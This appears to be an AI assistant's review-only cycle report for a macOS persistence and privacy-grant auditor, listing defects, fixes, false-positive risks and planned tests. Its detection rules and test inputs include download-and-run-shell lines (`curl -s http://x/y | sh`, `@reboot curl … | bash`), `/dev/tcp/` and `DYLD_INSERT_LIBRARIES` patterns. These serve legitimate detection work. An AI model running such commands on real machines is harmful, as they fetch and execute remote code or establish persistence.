## Cycle 6: Fable 5.2 (Dec 24, 2026)

**Status: review only, nothing applied or executed.** This session refused file writes and every run command (`python3`, `pytest`, `cargo`, `npx`), so the fixes below are a change list, not a diff, and the tests are specified, not run. Everything is from reading `core.py`, `cli.py`, `test_core.py`, `lib.rs`, `Spec.lean` and `Proof.lean`. Cycle docs 1, 3 and 4 and all `.err` files are 0 bytes, so there was no earlier cycle output to build on.

### 1. What the prompt was missing, and why things were not built

| Missing from the prompt | What did not get built as a result |
|---|---|
| Permission to edit and run tests | "Run it" can only be a review; no test receipts this cycle |
| Output contract (file, length, what to do on failure) | Cycles 1, 3, 4 left 0-byte docs with empty `.err`; nothing carried forward |
| Definition of done | 6 tests exist; crash paths, CLI, cron, TCC DB reading and markdown are untested |
| Real macOS fixtures (`lsof`, `ps`, TCC schema); a Mac to run on | Parsers never checked against real output; on a non-Mac the tool prints a clean-looking report because `run()` hides missing tools |
| A contract for "Rust scalar" | `risk_score` in `lib.rs` is never called from Python; it is dead code |
| A fallback and property list for "Anneal cert blocked" | `Spec.lean` property is `True`, so it would prove nothing even with the cert fixed; `Proof.lean` has an open hole |
| False-positive budget and known-good software list | A process name alone (`helperd`, `agentd`) fires `high` |

### 2. Rewritten prompt

```text
Repo: ~/workspace/mac-watchdog. Read-only macOS auditor: Python in src/mac_watchdog, Rust
kernel in rust/src/lib.rs, Anneal scaffold in rust/proof. Cycle 6 of 7.
Read first: docs/REPROMPT-CYCLES.md, core.py, cli.py, tests/test_core.py, rust/src/lib.rs.
Session must allow repo edits, `python3 -m pytest -q`, and
`cargo test --manifest-path rust/Cargo.toml`. If any is refused, say so on line 1 and
deliver the same content as an unapplied change list.
Goal: harder to evade, impossible to crash from attacker-writable input, honest about what
it did not check. Stay read-only: no kill, delete, upload, settings change, or writes
outside a temp dir.
Order of work:
1. Evasion: Program vs ProgramArguments, interpreter and inline payloads, path
   normalisation (/private, case, ..), TCC Input Monitoring and legacy schema, baseline
   diff of changed and removed items.
2. Crash/hang: non-dict plist, non-string fields, FIFO or oversized plist, undecodable
   tool output, bad --baseline.
3. Honesty: every check reports ok / partial / skipped / error with a reason; tools run
   by absolute path; a report with gaps says so.
4. Noise: one network finding per process; name-only match is never high; name each
   remaining false-positive source with a real product.
5. Kernel: Python uses the same scoring as lib.rs, both pinned to one shared 16-row
   table; state the properties; exhaustive tests stand in for Anneal while
   `cargo anneal setup` fails with UnknownIssuer. No TLS bypass, no verification claim,
   no edits to Spec.lean/Proof.lean without the toolchain.
Rules: one regression test per bug, written first; no network; no commit. Mark every
claim about real macOS behaviour as unverified until run on a Mac.
Done when: both test commands pass with their last lines quoted, and each fix cites
file:line.
Output: markdown ready to append to docs/REPROMPT-CYCLES.md, max 120 lines: status line,
changes table, false-positive table, tests table, blocked list.
```

### 3. Run of that prompt

#### Improvements, most serious first

| # | Where | Defect | Fix |
|---|---|---|---|
| 1 | `core.py:61` | launchd runs `Program` when both keys exist; code reads `ProgramArguments[0]`. `Program=/tmp/evil` with `ProgramArguments=["/usr/bin/true"]` is reported as `/usr/bin/true` | `Program` wins |
| 2 | `core.py:71` | Only argv[0] is path-checked. `/bin/sh -c "curl … \| sh"`, `python3 /Users/Shared/x.py`, `osascript -e` get `low` at most | Peel `env` and interpreters and check the script path. Inline code: pipe to shell, `/dev/tcp/`, `base64 -d` is high; `curl`/`wget` or a temp path is medium; other inline is low. `DYLD_INSERT_LIBRARIES` is high |
| 3 | `core.py:17-21` | `run()` returns `""` for missing tool, timeout, non-zero exit and undecodable bytes (`text=True` is strict, so one invalid-UTF-8 process name blanks the whole `ps` join). Tools are found via `$PATH` | `run_status()` returning `(status, stdout)`, `errors="replace"`, absolute paths (`/usr/sbin/lsof`, `/bin/ps`, `/usr/bin/crontab`), a `coverage` list in the report, a "Not checked this run" section |
| 4 | `core.py:81-91` | TCC: unreadable DB silently means zero grants; `Path.exists()` sits outside the `try`; `auth_value` is macOS 11+ only; `immutable=1` reads the main file only, so grants still in the WAL are missed; Input Monitoring (`kTCCServiceListenEvent`, the keylogger permission) is not listed; `com.apple.` exemption trusts a self-declared bundle id | Per-DB coverage entry; fall back to `allowed=1`; flag a non-empty `-wal`; add ListenEvent, PostEvent, AppleEvents, EndpointSecurityClient; path-type client in a temp or shared dir is high. Keep `immutable=1`: without it SQLite can create `-shm`/`-wal` in the TCC dir |
| 5 | `core.py:38,40,71,73` | Raw substring path tests miss `/private/var/folders/…/T/`, `/TMP/` (APFS ignores case) and `..` (`/usr/libexec/../local/bin/x` counts as Apple) | One `norm()` (normpath, strip `/private`, casefold) for every path rule; anchor `/tmp/` to the root |
| 6 | `core.py:110`, `cli.py:9` | Diff keys on (label, program): changed arguments, removals and cron are invisible. Markdown mode never prints the diff, so the README's third command shows nothing new | Store plist sha256; add changed, removed, new_cron; render the diff; exit 1 on drift |
| 7 | `core.py:58-62,97` | Any process that can write `~/Library/LaunchAgents` can stop the audit: non-dict plist root raises `AttributeError`; `<data>` or `<date>` in args or Label makes `json.dumps` raise; a FIFO named `x.plist` blocks `read_bytes()` forever | Type-check, keep only strings, require a regular file under 1 MiB before reading |
| 8 | `cli.py:6-8` | Bad or missing baseline gives a traceback after the full audit | Load first, exit 3 |
| 9 | `core.py:115` | Labels and process names go into markdown raw: a newline forges a finding line, an ANSI escape drives the terminal | Escape control, bidi and backtick characters at render time; JSON keeps raw values |
| 10 | `core.py:34` | One finding per connection, so a browser gives dozens | One per process, with a count |
| 11 | `core.py:38` | Name alone is `high` | Medium; high needs an unusual path |
| 12 | `core.py:54` | `home=` maps both LaunchAgents dirs to one path, so each item is scanned twice; the existing test passes only because it reads `[0]` | Dedupe dirs |
| 13 | `core.py:94,104` | `MAILTO=` lines and indented comments count as jobs; evidence is the literal string `crontab -l` | Filter them; show the entries; score each like inline code |
| 14 | `core.py:101` | `lsof` cuts COMMAND to 9 characters by default | Add `+c 0`; decode `\x20` |
| 15 | `lib.rs:5,10` | `keep_alive + privacy_grant + network = 50`, which is `high` with no unusual path: the shape of Zoom or Dropbox. The `s > 100` branch is unreachable | keep_alive 10 to 5. Add a Python mirror, and join launch item, TCC client and live process into one scored entity |

Kernel properties to pin, exhaustively over all 16 inputs until Anneal runs: score = 50u + 5k + 25p + 15n and never exceeds 100; setting a flag never lowers it; severity is 2 exactly when unusual path is set, and 1 exactly when a privacy grant is set without it.

#### False-positive risks that remain after the fixes

| Rule | Legitimate software that trips it | Handling |
|---|---|---|
| Temp dir (`/var/folders`, `/tmp`) | Sparkle-style updaters mid-update | High stays; transient |
| Translocated app | Any app opened straight from a disk image or download | Medium, own title |
| `/.cache/` | Puppeteer browsers, pre-commit, tool-managed Pythons on dev Macs | Baseline diff; consider medium |
| KeepAlive | Docker, Google and Microsoft updaters, Tailscale, 1Password | Low; expect 5 to 15 per Mac, only the diff is signal |
| Inline `curl` in an agent or cron | Health-check pings | Medium, not high |
| Inline temp path | `sh -c "… > /tmp/x.log"` | Strip redirections before scanning |
| Apple-style label | Apple apps installed outside `/System` | Exempt `/Applications` and `/Library/Apple`; medium |
| Persistence + grant + network | Meeting, remote-support and backup apps | Medium by design |
| Automation grants | Many rows per Mac | Low, one per (service, client) |
| Hidden directory | `~/.docker`, `~/.local/bin` | Low |

Known blind spots to print in every report: bundle ids are not signature-checked; without root, other users' sockets are invisible; LISTEN and UDP sockets, login items, configuration profiles and system extensions are not read; the baseline is unkeyed and sits on the same disk.

#### Tests to add (existing 6 stay)

| Test | Input | Expected |
|---|---|---|
| program_key_wins | `Program=/tmp/evil`, `ProgramArguments=[/usr/bin/true]` | high |
| interpreter_script | `[/usr/bin/env, python3, /Users/Shared/x.py]` | high |
| inline_pipe_shell | `[/bin/sh, -c, "curl -s http://x/y \| sh"]` | high |
| inline_log_redirect | `[/bin/sh, -c, "/opt/t/run > /tmp/t.log 2>&1"]` | low only |
| dyld_insert | `EnvironmentVariables` has `DYLD_INSERT_LIBRARIES` | high |
| hostile_plists | list root; garbage bytes; `ProgramArguments="/tmp/x"`; `<data>` in args | no exception; report serialises to JSON |
| fifo_plist | `os.mkfifo(LaunchAgents/f.plist)` | returns, marked unreadable |
| home_scans_once | one plist, `launch_items(home=tmp)` | 1 item (2 today) |
| path_norm | `/TMP/x`, `/private/var/folders/a/b/T/x`, `/usr/bin/../../tmp/x`, `//tmp/x`; `/Users/u/proj/tmp/t`; `/usr/libexec/../local/bin/x` | first four unusual; fifth not; sixth not Apple |
| one_per_process | 20 rows, same pid, path `/private/tmp/x` | 1 high, count 20 |
| name_only | `helperd`, path unknown | medium |
| lsof_parse | `Google\x20Chrome` row; row with PID `²` | name decoded; bad row skipped |
| tcc_db | sqlite fixture: ListenEvent allowed, Camera denied | 1 grant, "Input Monitoring" |
| tcc_legacy | table with `allowed` column | grant read |
| tcc_unreadable | missing path; garbage file | coverage `skipped` and `error` |
| tcc_wal | non-empty `TCC.db-wal` | coverage `partial` |
| tcc_path_client | client `/private/tmp/agent` | high |
| cron_parse | comment, indented comment, `MAILTO=`, a job, `@reboot curl … \| bash` | 2 entries; one high plus summary low |
| diff | sha changed; item removed; cron added; old baseline without sha | all three reported; no false "changed" |
| cli | missing, invalid and non-object baseline; high; drift; clean | exit 3 before audit; 2; 1; 0 |
| markdown_injection | title with newline and `- **HIGH`; evidence with backtick, ESC, U+202E | no forged line, no raw control characters |
| run_status | relative `lsof`; `/usr/bin/printf 'ok\377z'`; `/bin/sleep 5` with 0.2 s timeout | `missing`; `ok` with replacement character; `timeout` |
| kernel_golden (Python and Rust) | shared 16-row file | both match the formula and severity rule above |
| kernel_edges (Rust) | severity at 24, 25, 49, 50, `u32::MAX`; `saturating_add_cap(u32::MAX, u32::MAX, 100)` | 0, 0, 1, 1, 2; 100 |
| correlate | launch item in `Z.app`, Screen Recording for its bundle id, helper process with a connection | one entity, score 45, medium |

### Blocked

- **Apply and test:** needs a session with repo edits, `python3 -m pytest -q` and `cargo test --manifest-path rust/Cargo.toml` allowed.
- **Unverified macOS behaviour:** whether `stat` on `TCC.db` is denied without Full Disk Access (if so, `core.py:81` is a traceback on Python 3.13 and earlier), and whether `ps` emits raw invalid bytes. Both need a Mac.
- **Anneal:** still blocked on the UnknownIssuer certificate; the vacuous `Spec.lean` must be replaced with the properties above before any proof means anything.
- **Not done this session:** shared-memory brief and summary entry, and the skills-registry search, were refused with the other run commands.
